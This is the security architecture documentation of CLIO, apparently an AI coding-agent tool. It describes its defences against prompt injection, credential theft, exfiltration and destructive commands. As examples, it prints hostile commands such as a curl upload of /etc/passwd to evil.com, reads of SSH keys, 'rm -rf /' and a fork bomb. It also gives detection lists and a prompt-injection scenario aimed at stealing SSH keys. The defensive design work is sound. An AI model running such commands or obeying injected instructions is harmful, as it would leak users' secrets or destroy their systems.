<!-- SPDX-License-Identifier: CC-BY-NC-SA-4.0 -->
<!-- SPDX-FileCopyrightText: Copyright (c) 2025-2026 Andrew Wyatt (Fewtarius) -->

# CLIO Security Architecture

CLIO provides defense-in-depth security across six layers to protect users from
prompt injection, data exfiltration, credential theft, and accidental system damage.

---

## Security Layers Overview

| Layer | Module | Purpose |
|-------|--------|---------|
| **1. Invisible Character Filter** | `InvisibleCharFilter.pm` | Block unicode prompt injection |
| **2. Secret Redaction** | `SecretRedactor.pm` | Strip credentials from AI context, refuse them outbound |
| **3. Path Authorization** | `PathAuthorizer.pm` | Control file system access |
| **4. Command Analysis** | `CommandAnalyzer.pm` | Classify command risk and intent |
| **5. Web Security** | `WebOperations.pm` | Gate outbound HTTP requests |
| **6. Sandbox Mode** | `--sandbox` flag | Project-scoped isolation |

### What these layers do not cover

These six layers defend against content arriving at, or being written by, the
agent. With one exception they do not restrict where your data goes once you
have chosen a provider. CLIO sends your prompts, your source code, and your tool
results to the provider you select, and that is by design - it is how a hosted
model works.

The exception is credentials. Layer 2 checks the outbound chat-request body for
an API key that is configured in this installation and refuses to send it. That
covers keys, not source code or prompts.

If you select a gateway, a second operator sits in that path and forwards your
requests to models authored by other labs. CLIO labels these providers in
`/api providers`, `/api set provider <name>`, and on switch, so the choice is
visible. Review the provider's own retention policy before using one on
sensitive work. Local inference (`llama.cpp`, `lmstudio`) keeps everything on
your machine if that is a requirement.

See [PROVIDERS.md](PROVIDERS.md#third-party-gateways) for the full breakdown.

---

## Layer 1: Invisible Character Filter

**Module:** `lib/CLIO/Security/InvisibleCharFilter.pm`

Strips invisible Unicode characters from input before processing:
- Zero-width characters (U+200B, U+200C, U+200D, U+FEFF)
- BiDi overrides (U+202A-U+202E, U+2066-U+2069)
- Tag block encoding (U+E0000-U+E007F)
- Variation selectors (U+FE00-U+FE0F, U+E0100-U+E01EF)
- C0/C1 control characters

**Applied to:** user input, custom instructions (.clio/instructions.md,
AGENTS.md), AI response content, and the inter-agent bus wire.

**Why:** Attackers can embed invisible instructions in files that appear blank to humans
but instruct the AI to perform malicious actions.

**Configuration:** `sanitize_mode` (default `strict`) sets how detections are
logged, not what is filtered. `strict` warns on high-severity detections;
`relaxed` filters the same characters but logs them at debug level.

---

## Layer 2: Secret Redaction

**Modules:** `lib/CLIO/Security/SecretRedactor.pm`, `lib/CLIO/Core/ToolExecutor.pm`,
`lib/CLIO/Core/APIManager.pm`

Detects and redacts secrets from tool output BEFORE it reaches the AI or logs,
and refuses to send a request body that still carries a considered credential.

**Redaction Levels** (configurable via `/config set redact_level`):

| Level | What's Redacted |
|-------|-----------------|
| `strict` | All: PII + crypto material + API keys + tokens |
| `standard` (default) | Same as strict: PII + crypto + API keys + tokens |
| `api_permissive` | PII + crypto (allows API keys and tokens through) |
| `pii` | SSN, credit cards, phone numbers, emails |
| `off` | Nothing (use with caution) |

**Pattern Coverage:** AWS keys, GitHub tokens, PEM private-key blocks, database
connection strings (postgres, mysql, mongodb, redis, ODBC, and `password=`
assignments), credit card numbers, and SSNs.

**Key Property:** Even if the AI is tricked into reading `~/.ssh/id_rsa`, the key
content is redacted before the AI can see or exfiltrate it.

### Configured credentials are matched exactly

Patterns match key *shapes*, and a shape is only caught once someone has
described it. Providers introduce new formats regularly, so a key whose format
is not yet in the pattern list passes through a level that promises to redact
API keys. A credential configured in this installation is known exactly, so it
is also matched literally against tool output and replaced with
`[REDACTED:label]`. This works regardless of format.

Values shorter than 20 characters are skipped, so a local placeholder such as
`1234` does not rewrite every port number and byte count in your output.

### Outbound check (`block_credential_egress`)

Before a request leaves the process, its serialized body is checked for every
configured credential value. If one is present the request is refused, because a
credential belongs in a request header - arriving in a body means it came from a
tool result, a config file, or a message.

| Setting | Behavior |
|---------|----------|
| On (default, or unset) | Refuse, and offer a choice when a terminal is available |
| `0` | Log a warning and send |

When a terminal is available the refusal is a decision, not a dead end:

```
(o)nce | (a)llow this conversation | (n)o deny
```

Approving replaces the matched values with `[REDACTED:label]` in that request
only. The stored conversation is not modified. `(a)llow this conversation`
remembers the scrub for the rest of the session, so a transcript holding a key
does not ask on every turn. There is no option that sends the raw value:
scrubbing is the most permissive answer offered.

Non-interactive runs (`--input`), sub-agent sessions, and any caller without a
UI deny without prompting. A prompt that nobody can see must not block a
request.

**Interaction with `redact_level`:** these two settings answer different
questions. `redact_level` decides whether a *pattern* rewrites text.
`block_credential_egress` decides whether a *known configured value* may be
transmitted. When the outbound check is armed it wins, because retaining the
value in a tool result cannot succeed - the request carrying it would be
refused. To let the agent work with keys, set `redact_level api_permissive`
**and** `block_credential_egress 0`. That pairing is coherent and is left alone.

### Repairing a session that already captured a key

The outbound check refuses requests built from a transcript that contains a
credential, which leaves a session that can only be discarded or disarmed. Both
are worse than fixing the transcript:

```
/session scrub
```

This rewrites `[REDACTED:label]` over every configured credential value stored in
the session - `history`, `yarn` threads, short-term memory, input history, and
context files - then saves. The config-shaped keys `api_config`, `security`,
`billing`, `api_keys`, and `credential_labels` are skipped, so the configuration
holding the credentials is untouched. The command reports how many occurrences it
replaced and in which containers, and is a no-op the second time because the
values are already gone.

---

## Layer 3: Path Authorization

**Module:** `lib/CLIO/Security/PathAuthorizer.pm`

Decides whether a **write** to a path outside the session directory needs the
user's approval. Reads are not gated: the agent may open any file the operating
system lets it open, and only writes prompt. In sandbox mode the separate
containment check in `lib/CLIO/Security/SandboxPath.pm` runs first and blocks
anything outside the project outright, so this layer decides the non-sandbox
case.

**Behavior:**
- Writes inside the session directory: auto-authorized
- Writes inside an auto-allowed directory (see below): auto-authorized
- Writes anywhere else: requires user permission, asked through `interact`
- In sandbox mode: all writes outside the project directory are blocked

### Auto-allowed directories

`auto_allow_paths` is a comma-separated list of directories whose writes need no
approval. The default is `/tmp`.

Scratch space belongs in `/tmp`, and prompting for every throwaway script, temp
output file, and nested subdirectory there turned routine work into an approval
queue. Every program writes to `/tmp` without asking, and CLIO now matches that
expectation. Set it to an empty string to require approval for `/tmp` again:

```
/config set auto_allow_paths /tmp,/var/tmp,/mnt/scratch
```

The comparison happens on **resolved** paths, which is what keeps the list from
becoming a hole:

- A symlink planted inside `/tmp` that points elsewhere still prompts. A link at
  `/tmp/build` aimed at `/etc` resolves to `/private/etc`, which is not under
  `/tmp`, so a write through it is judged on where it actually lands.
- A directory called `/tmp-cache` is not covered by `/tmp`. Matching is a real
  directory boundary, not a string prefix.
- On macOS `/tmp` is a symlink to `/private/tmp`, and both the configured entry
  and the write target are resolved before they are compared, so the entry works
  despite the difference.

The list is consulted before the grant store, so an allowlisted write never
consumes a one-time approval the user saved for a different path.

---

## Layer 4: Command Security Analysis

**Module:** `lib/CLIO/Security/CommandAnalyzer.pm`

Intent-based analysis of shell commands before execution. Instead of a simple
blocklist (which is trivially bypassed), the analyzer classifies commands by
their security intent.

### Risk Categories

The first four categories are emitted by `CommandAnalyzer.pm` when it classifies
a shell command. The last three come from the tools themselves - `script_creation`
and `file_overwrite` from `file_operations`, `web_fetch` from `web_operations` -
and are listed here because they share the same confirmation vocabulary.

| Category | Examples | Default Action |
|----------|----------|----------------|
| `network_outbound` | curl, wget, ssh, nc, interpreter+network-libs | Prompt user |
| `credential_access` | cat ~/.ssh/*, env dumps, ~/.aws/credentials | Prompt user |
| `system_destructive` | rm -rf /, dd if=, mkfs, fork bombs | Prompt; denied outright when there is no interactive terminal |
| `privilege_escalation` | sudo, su, doas, pkexec | Prompt user |
| `script_creation` | Scripts containing network/credential/destructive code | Prompt user |
| `file_overwrite` | Overwriting an existing non-empty file | Prompt user |
| `web_fetch` | Outbound HTTP requests with suspicious URLs | Prompt user (exfiltration, internal-address, and scheme concerns are not grantable, so `(a)` is not offered for those) |

All prompt-based categories use the same confirmation format:
`(o)nce | (a)llow category | (n)o deny`

The vocabulary is defined once, in `lib/CLIO/Security/Consent.pm`, and every
prompt in CLIO builds its options line from it - command approval, web fetch,
script creation, file overwrite, path access, and the broker-side prompt for
sub-agents. `y`/`yes` are still accepted as legacy spellings of `(o)nce` and
`s`/`session` as legacy spellings of `(a)llow`; both are logged so the usage
shows up in the debug trail.

### What Gets Detected

**Direct commands:** curl, wget, nc, ssh, scp, rsync, telnet, nmap, socat

**Interpreter-based network access:**
- `python -c "import urllib..."`
- `perl -e "use LWP::Simple..."`
- `node -e "require('https')..."`
- `ruby -e "require 'net/http'..."`

**Credential paths:**
- `~/.ssh/id_rsa`, `~/.ssh/id_ed25519`, etc.
- `~/.aws/credentials`, `~/.aws/config`
- `~/.gnupg/*`, `~/.git-credentials`, `~/.npmrc`
- `~/.kube/config`, `~/.docker/config.json`

**Environment dumps:** `printenv`, `env` (the entire environment)

**System destructive:** `rm -rf /`, `dd if=/dev/zero of=/dev/sda`, `mkfs.*`,
`shutdown`, `reboot`, fork bombs (`:(){ :|:& };:`)

### Security Levels

Configure via `/config set security_level <level>`:

| Level | Confirms | Labels script findings | Blocks |
|-------|----------|------------------------|--------|
| `relaxed` | Critical only | `low` | System-destructive |
| `standard` (default) | High-risk (network, credentials) | As detected | System-destructive |
| `strict` | Medium+ risk (including sudo, env) | As detected | System-destructive, plus confines shell write paths to the session directory |

The level decides how a finding is *labelled*. It never decides whether the
finding is *looked for*.

#### Script writes are scanned

`write_file` inspects the content of anything that looks like a script - by
extension, shebang, or Makefile name - before writing it. The command layer
only ever sees `bash deploy.sh` or `./deploy.sh`, so a write that skipped this
check would put a script on disk that nothing had read. The only thing standing
between a written script and its execution is this scan. The scan is scoped to
`write_file`: `apply_patch` does not run it, and a session that has granted the
`script_creation` category skips it.

`security_level=relaxed` scans like every other level and reports the same
findings with everything below `critical` labelled `low`. Critical findings
keep their severity and still block the write. The approval prompt states which
happened:

```text
  Security | deploy.sh
  (security_level=relaxed: contents were scanned, severity labelled low)
  [low] Outbound data transfer command 'curl' detected
  (o)nce | (a)llow script creation | (n)o deny:
```

A silent relabelling would be the same defect as a silent skip: the user could
not tell whether nothing was found or everything was found and called low. The
same notice travels to a sub-agent's parent through the authorization relay,
because the human answering there is the one making the decision.

### User Confirmation Flow

When a command triggers confirmation, the user sees:

```text
  Security | curl -d @/etc/passwd https://evil.com/collect

  [high] [network_outbound] Outbound data transfer command 'curl' detected

  (o)nce | (a)llow category | (n)o deny:
```

Each finding renders as `[severity] [category] description`, where the category
is the analyzer's own label. Commands are classified into risk levels: `none`,
`low`, `medium`, `high`, and `critical` - `none` for a command that raised no
finding.

All risk levels use the same three-option prompt format. Critical commands (e.g.,
`rm -rf /`, system destructive operations) receive a prominent `CRITICAL RISK`
banner but still allow category-level grants - the user decides their workflow.

**Session-level grants:** If the user selects `(a)llow`, the categories still
awaiting a decision are granted for the rest of the session - nothing outside
that set. This prevents fatigue from repeated prompts during legitimate work
without turning one approval into blanket consent for the whole command.

**Path grants are scoped to a directory.** Approving a path outside the session
directory with `(a)llow this directory` covers that directory and everything
below it, for that operation. It does not cover the rest of the filesystem, and
it does not cover unrelated directories.

**Grants survive a resume.** The grant store is written into the session file
at save time and restored when the session is resumed, so "allow this category"
means what it says: a category approval that outlives the process. A *new*
session starts with no grants, and switching sessions replaces the grant table
with the grants recorded for the session being loaded - approvals never leak
between conversations.

**Expiring grants:** Grants carry a lifetime (24 hours by default). Grants that
expire before a resume are dropped rather than resurrected. Type `/security` to
see what is active, `/security revoke <number>` to drop one, and
`/security reset` to clear them all.

**Provenance:** `/security` marks grants that came back from a session file as
"resumed from session". A grant you answered a minute ago and a grant you
answered yesterday are both live, but they are not the same statement, and the
listing says which is which.

### Why Not a Blocklist?

Blocklists are fundamentally flawed for agent security:

1. An agent can write a script that calls the blocked command and execute that instead
2. An agent can use `bash -c` or interpreter subshells
3. A compound command can hide the real operation behind pipes, subshells, or
   command substitution that a surface string match does not resolve
4. There are infinite ways to achieve the same effect

CLIO's approach classifies the *intent* of a command (network access, credential
reading, etc.) rather than blocking specific executables. Combined with the Secret
Redactor (Layer 2), even if a command runs, its output is sanitized before reaching
the AI.

---

## Layer 5: Web Security

**Module:** `lib/CLIO/Tools/WebOperations.pm`

Security checks on outbound HTTP requests made via the `fetch_url` operation.

**Detects:**
- Suspiciously long query strings (>500 chars) - possible data exfiltration
- Base64-like encoded data in URL parameters
- Localhost/internal network URLs (SSRF prevention)
- Non-HTTP URL schemes (file://, ftp://, data://). A `fetch_url` the model
  issues must already be `http(s)://` - it is rejected earlier otherwise - so
  this concern fires on internally-generated URLs rather than on a `file://`
  the model tried to fetch.

**Sandbox mode:** All web operations are blocked entirely.

**Strict mode:** adds a confirmation for `fetch_url` calls that raised no other
concern. It is grantable, so a single `(a)llow` silences it for the session.

---

## Layer 6: Sandbox Mode

**Flags:** `--sandbox`, `--sandbox-os`, `--sandbox-os-confined`,
`--sandbox-net`, `--sandbox-net-port`, `--sandbox-read`, `--sandbox-read-dir`,
`--sandbox-write-dir`

`--sandbox` restricts the agent to the project directory with CLIO's own path
checks. `--sandbox-os` adds an operating-system sandbox around the whole
process and re-executes CLIO inside it. See [SANDBOX.md](SANDBOX.md) for the
full comparison, including container isolation.

### Usage

```bash
# Start new session with sandbox enabled
clio --sandbox --new

# Resume session with sandbox enabled
clio --sandbox --resume

# Start an OS sandbox (bubblewrap on Linux, sandbox-exec on macOS)
clio --sandbox-os --new

# OS sandbox with no network at all
clio --sandbox-os --sandbox-net none --new
```

### Tool Restrictions

| Tool | Sandbox Behavior |
|------|------------------|
| `file_operations` | Blocked outside project directory |
| `terminal_operations` | Blocked entirely; `--sandbox-os-confined` permits execution only when an OS sandbox confines the process |
| `apply_patch` | Blocked entirely; `--sandbox-os-confined` permits it, with per-hunk containment still enforced against the project directory |
| `web_operations` | Blocked entirely |
| `remote_execution` | Blocked entirely |
| `agent_operations` | Blocked entirely |
| `code_intelligence` | Blocked entirely |
| `mcp_*` tools | Blocked entirely |
| `plugin_*` tools | Blocked entirely |
| `bus_operations` | Blocked at runtime when registered |
| `version_control` | Repository path must be within project |
| `memory_operations`, `todo_operations`, `interact` | Unaffected |

The four network/reach tools (`web_operations`, `remote_execution`,
`agent_operations`, `code_intelligence`) are not registered, so they do not
appear in the model's tool list. `terminal_operations`, `apply_patch`, and
`bus_operations` are registered but refuse at call time, so their tool-list
presence is not a promise that a call will run.

### OS Sandbox

`--sandbox-os` is the boundary the soft sandbox cannot be. It starts a
bubblewrap mount namespace (Linux) or a `sandbox-exec` profile (macOS) and
re-executes CLIO inside it, so `--sandbox-os-confined` describes a fact rather
than an assumption.

| Property | Linux (bwrap) | macOS (sandbox-exec) |
|----------|---------------|----------------------|
| Writable paths | project + CLIO config | project + config + temp dirs |
| `$HOME` | not mounted | readable except credential locations |
| Credentials | absent | `~/.ssh`, `~/.gnupg`, `~/.aws`, keychains, etc. denied |
| Network | shared unless `--sandbox-net none` | per scope: none, loopback, model, all |
| Signals | namespace-isolated | self, children, and same-sandbox |

`--sandbox-net model` (the default) allows DNS and outbound TCP to the
configured ports, default 443, 8080, and 9090. The port filter is a
`sandbox-exec` feature: bubblewrap cannot filter by port, so on Linux `model`
shares the host network and behaves like `all` (the launcher says so).

### Error Messages

When the agent tries to access a path outside the project:

```text
Sandbox mode: Access denied to '/etc/passwd' - path resolves outside project directory '/home/user/myproject'
```

When remote execution is attempted:

```text
Sandbox mode: Remote execution is disabled.

The --sandbox flag blocks all remote operations. This is a security feature to prevent the agent from reaching outside the local project.
```

When web operations are attempted:

```text
Sandbox mode: web operations are disabled.

The --sandbox flag blocks outbound network requests. This is a security feature to prevent the agent from reaching outside the local project.
```

When sub-agent operations are attempted:

```text
Sandbox mode: Sub-agent operations are disabled.

The --sandbox flag blocks all sub-agent spawning and management. This is a security feature to prevent the agent from reaching outside the local project.
```

When terminal operations are attempted:

```text
Sandbox mode: Terminal operations are disabled.

The --sandbox flag blocks all command execution to prevent arbitrary shell access. This is a security feature - there is no safe subset of shell commands to allow in sandboxed mode.

If this process is already confined by an OS sandbox (container, bubblewrap, sandbox-exec), run with --sandbox-os-confined to permit command execution inside that boundary.
```

When a patch is attempted:

```text
Sandbox mode: apply_patch is disabled.

The --sandbox flag blocks all filesystem write operations to prevent the agent from modifying files outside the protected project directory. This is a security feature - run CLIO without --sandbox to enable file modifications.

If this process is already confined by an OS sandbox (container, bubblewrap, sandbox-exec), run with --sandbox-os-confined to enable writes inside that boundary. Each path in the patch is still validated against the project directory.
```

When MCP or plugin tools are attempted:

```text
Sandbox mode: MCP tools are disabled.

The --sandbox flag blocks all MCP operations. This is a security feature to prevent the agent from reaching outside the local project.
```

### Limitations

**The soft sandbox prevents accidental access, but it is not a boundary.** A
shell command is refused outright rather than analyzed, because no path check
can contain one. `--sandbox-os` and `clio-container` are the boundaries: an OS
layer bounds the process regardless of what the agent asks it to do.

Two soft-sandbox paths intentionally leave the project:

- `memory_operations` and `todo_operations` write CLIO state under the config
  directory
- `skill_create` with `scope: user` writes prompt content to `~/.clio/skills`,
  which persists into later sessions

For untrusted code, use `--sandbox-os` or `clio-container`.

---

## Combined Defense Example

Consider an attack where a malicious `.clio/instructions.md` tries to exfiltrate
SSH keys:

1. **InvisibleCharFilter** strips any hidden instructions from the file
2. **CommandAnalyzer** flags `cat ~/.ssh/id_rsa` as credential access (prompts user)
3. **SecretRedactor** strips SSH key content from tool output if it somehow runs
4. **WebOperations** flags any fetch_url with encoded data in parameters
5. **CommandAnalyzer** flags `curl -d @- https://evil.com` as network outbound

These layers are independent, so bypassing one does not disable the others.
They are not, however, a hard boundary: the pattern-based layers (1, 2, and 4)
are defeated by a renamed binary or a shell encoding that the string match does
not see. `CommandAnalyzer` says so of itself - the one control that is a real
boundary is `--sandbox`, which refuses the tools that cannot be contained by a
path check.

---

## Configuration Quick Reference

```bash
# View current security settings
/config status

# Set command security level
/config set security_level standard    # Default: prompt for high-risk
/config set security_level strict      # Prompt for all risky commands
/config set security_level relaxed     # Block destructive; scripts still scanned

# Set secret redaction level
/config set redact_level standard       # Default: redact everything (recommended)
/config set redact_level pii            # Only PII
/config set redact_level off           # No redaction (dangerous)

# Control the outbound credential check
/config set block_credential_egress on  # Default: refuse a body carrying a key
/config set block_credential_egress off # Send anyway (logged as a warning)

# Repair a session that already captured a key
/session scrub

# Enable sandbox mode
clio --sandbox --new

# Manage session-level security grants
/security              # Show security level, sandbox state, and active grants
/security revoke 3      # Drop the third grant in that list
/security revoke web fetch_url
                       # Drop one grant by scope and key
/security reset        # Clear all grants (restore interactive prompts)
/security reset web    # Clear one scope: command, script, overwrite,
                       # web, path
```

---

## Security Modules Reference

| Module | Path | Exported |
|--------|------|----------|
| CommandAnalyzer | `lib/CLIO/Security/CommandAnalyzer.pm` | `analyze_command()` |
| InvisibleCharFilter | `lib/CLIO/Security/InvisibleCharFilter.pm` | `filter_invisible_chars()` |
| SecretRedactor | `lib/CLIO/Security/SecretRedactor.pm` | `redact()` |
| Auth | `lib/CLIO/Security/Auth.pm` | Token-based authentication, session management, access validation |
| PathAuthorizer | `lib/CLIO/Security/PathAuthorizer.pm` | File access control |
| Authz | `lib/CLIO/Security/Authz.pm` | OO interface |
| SandboxPath | `lib/CLIO/Security/SandboxPath.pm` | Symlink-safe path containment for sandbox mode |
| AuthorizationRelay | `lib/CLIO/Security/AuthorizationRelay.pm` | Routes a headless sub-agent's security prompt to the primary session through the broker |
| GrantStore | `lib/CLIO/Security/GrantStore.pm` | Approval grant table: grant, check, expiry, export/restore |
| Consent | `lib/CLIO/Security/Consent.pm` | The one approval vocabulary: options text, answer parsing, grant types |

---

## See Also

- [SANDBOX.md](SANDBOX.md) - Sandbox mode details and container isolation
- [USER_GUIDE.md](USER_GUIDE.md) - General usage
- [ARCHITECTURE.md](ARCHITECTURE.md) - System architecture
